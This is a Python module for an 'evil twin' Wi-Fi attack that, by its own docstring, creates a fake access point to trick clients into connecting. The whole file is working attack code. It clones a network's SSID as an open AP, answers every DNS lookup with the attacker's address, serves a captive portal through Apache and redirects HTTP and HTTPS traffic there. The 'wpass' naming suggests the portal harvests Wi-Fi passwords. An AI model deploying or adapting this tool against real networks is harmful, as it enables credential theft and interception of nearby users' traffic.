#!/usr/bin/env python3
"""
Evil Twin Access Point Module
Creates a fake AP to trick clients into connecting
"""

import os
import subprocess
import time
import signal


class EvilTwinAP:
    def __init__(self, interface, ssid, channel):
        self.interface = interface
        self.ssid = ssid
        self.channel = channel
        self.hostapd_proc = None
        self.dnsmasq_proc = None
        self.apache_proc = None
        
    def setup(self):
        """Setup and launch Evil Twin AP"""
        try:
            print("[*] Setting up Evil Twin AP...")
            
            # Create configuration files
            if not self.create_hostapd_config():
                return False
            
            if not self.create_dnsmasq_config():
                return False
            
            # Configure network interface
            if not self.configure_interface():
                return False
            
            # Start services
            if not self.start_hostapd():
                return False
            
            if not self.start_dnsmasq():
                return False
            
            if not self.setup_captive_portal():
                return False
            
            # Configure iptables for captive portal
            self.configure_iptables()
            
            print("[✓] Evil Twin AP is running!")
            return True
            
        except Exception as e:
            print(f"[!] Setup error: {e}")
            self.stop()
            return False
    
    def create_hostapd_config(self):
        """Create hostapd configuration file"""
        config = f"""interface={self.interface}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.channel}
macaddr_acl=0
ignore_broadcast_ssid=0
auth_algs=1
wpa=0
"""
        
        try:
            with open('/tmp/hostapd_wpass.conf', 'w') as f:
                f.write(config)
            print("[✓] hostapd configuration created")
            return True
        except Exception as e:
            print(f"[!] Error creating hostapd config: {e}")
            return False
    
    def create_dnsmasq_config(self):
        """Create dnsmasq configuration file"""
        config = f"""interface={self.interface}
dhcp-range=192.168.1.10,192.168.1.100,12h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
listen-address=127.0.0.1
listen-address=192.168.1.1
address=/#/192.168.1.1
"""
        
        try:
            with open('/tmp/dnsmasq_wpass.conf', 'w') as f:
                f.write(config)
            print("[✓] dnsmasq configuration created")
            return True
        except Exception as e:
            print(f"[!] Error creating dnsmasq config: {e}")
            return False
    
    def configure_interface(self):
        """Configure network interface"""
        try:
            print(f"[*] Configuring {self.interface}...")
            
            # Bring interface down
            subprocess.run(['ip', 'link', 'set', self.interface, 'down'], 
                         check=True, capture_output=True)
            
            # Set IP address
            subprocess.run(['ip', 'addr', 'flush', 'dev', self.interface], 
                         check=True, capture_output=True)
            subprocess.run(['ip', 'addr', 'add', '192.168.1.1/24', 'dev', self.interface], 
                         check=True, capture_output=True)
            
            # Bring interface up
            subprocess.run(['ip', 'link', 'set', self.interface, 'up'], 
                         check=True, capture_output=True)
            
            print("[✓] Interface configured")
            return True
        except Exception as e:
            print(f"[!] Error configuring interface: {e}")
            return False
    
    def start_hostapd(self):
        """Start hostapd service"""
        try:
            print("[*] Starting hostapd...")
            
            # Kill any existing hostapd processes
            subprocess.run(['killall', 'hostapd'], capture_output=True)
            time.sleep(1)
            
            # Start hostapd
            self.hostapd_proc = subprocess.Popen(
                ['hostapd', '/tmp/hostapd_wpass.conf'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            
            time.sleep(2)
            
            if self.hostapd_proc.poll() is None:
                print("[✓] hostapd started")
                return True
            else:
                print("[!] hostapd failed to start")
                return False
                
        except Exception as e:
            print(f"[!] Error starting hostapd: {e}")
            return False
    
    def start_dnsmasq(self):
        """Start dnsmasq service"""
        try:
            print("[*] Starting dnsmasq...")
            
            # Kill any existing dnsmasq processes
            subprocess.run(['killall', 'dnsmasq'], capture_output=True)
            time.sleep(1)
            
            # Start dnsmasq
            self.dnsmasq_proc = subprocess.Popen(
                ['dnsmasq', '-C', '/tmp/dnsmasq_wpass.conf', '-d'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            
            time.sleep(1)
            
            if self.dnsmasq_proc.poll() is None:
                print("[✓] dnsmasq started")
                return True
            else:
                print("[!] dnsmasq failed to start")
                return False
                
        except Exception as e:
            print(f"[!] Error starting dnsmasq: {e}")
            return False
    
    def setup_captive_portal(self):
        """Setup web server for captive portal"""
        try:
            print("[*] Setting up captive portal...")
            
            # Copy web files to apache directory
            web_dir = '/var/www/html/wpass'
            os.makedirs(web_dir, exist_ok=True)
            
            # Copy portal files
            import shutil
            portal_src = 'web'
            if os.path.exists(portal_src):
                for file in os.listdir(portal_src):
                    src = os.path.join(portal_src, file)
                    dst = os.path.join(web_dir, file)
                    shutil.copy2(src, dst)
            
            # Configure Apache to serve portal
            apache_conf = f"""<VirtualHost *:80>
    ServerAdmin webmaster@localhost
    DocumentRoot {web_dir}
    
    <Directory {web_dir}>
        Options Indexes FollowSymLinks
        AllowOverride All
        Require all granted
    </Directory>
    
    ErrorLog /var/log/apache2/wpass_error.log
    CustomLog /var/log/apache2/wpass_access.log combined
</VirtualHost>
"""
            
            with open('/etc/apache2/sites-available/wpass.conf', 'w') as f:
                f.write(apache_conf)
            
            # Enable site and restart Apache
            subprocess.run(['a2ensite', 'wpass'], capture_output=True)
            subprocess.run(['systemctl', 'restart', 'apache2'], capture_output=True)
            
            print("[✓] Captive portal configured")
            return True
            
        except Exception as e:
            print(f"[!] Error setting up captive portal: {e}")
            return False
    
    def configure_iptables(self):
        """Configure iptables for captive portal"""
        try:
            print("[*] Configuring iptables...")
            
            # Enable IP forwarding
            subprocess.run(['sysctl', '-w', 'net.ipv4.ip_forward=1'], capture_output=True)
            
            # Flush existing rules
            subprocess.run(['iptables', '-F'], capture_output=True)
            subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
            
            # Redirect HTTP traffic to captive portal
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'PREROUTING', 
                '-i', self.interface, '-p', 'tcp', '--dport', '80', 
                '-j', 'DNAT', '--to-destination', '192.168.1.1:80'
            ], capture_output=True)
            
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'PREROUTING', 
                '-i', self.interface, '-p', 'tcp', '--dport', '443', 
                '-j', 'DNAT', '--to-destination', '192.168.1.1:80'
            ], capture_output=True)
            
            # Allow established connections
            subprocess.run([
                'iptables', '-A', 'FORWARD', '-m', 'state', 
                '--state', 'ESTABLISHED,RELATED', '-j', 'ACCEPT'
            ], capture_output=True)
            
            print("[✓] iptables configured")
            
        except Exception as e:
            print(f"[!] Error configuring iptables: {e}")
    
    def stop(self):
        """Stop Evil Twin AP and cleanup"""
        print("[*] Stopping Evil Twin AP...")
        
        try:
            # Stop processes
            if self.hostapd_proc:
                self.hostapd_proc.terminate()
                self.hostapd_proc.wait()
            
            if self.dnsmasq_proc:
                self.dnsmasq_proc.terminate()
                self.dnsmasq_proc.wait()
            
            # Kill any remaining processes
            subprocess.run(['killall', 'hostapd'], capture_output=True)
            subprocess.run(['killall', 'dnsmasq'], capture_output=True)
            
            # Flush iptables
            subprocess.run(['iptables', '-F'], capture_output=True)
            subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
            
            # Disable Apache site
            subprocess.run(['a2dissite', 'wpass'], capture_output=True)
            subprocess.run(['systemctl', 'restart', 'apache2'], capture_output=True)
            
            # Cleanup config files
            for file in ['/tmp/hostapd_wpass.conf', '/tmp/dnsmasq_wpass.conf']:
                if os.path.exists(file):
                    os.remove(file)
            
            print("[✓] Evil Twin AP stopped")
            
        except Exception as e:
            print(f"[!] Cleanup error: {e}")
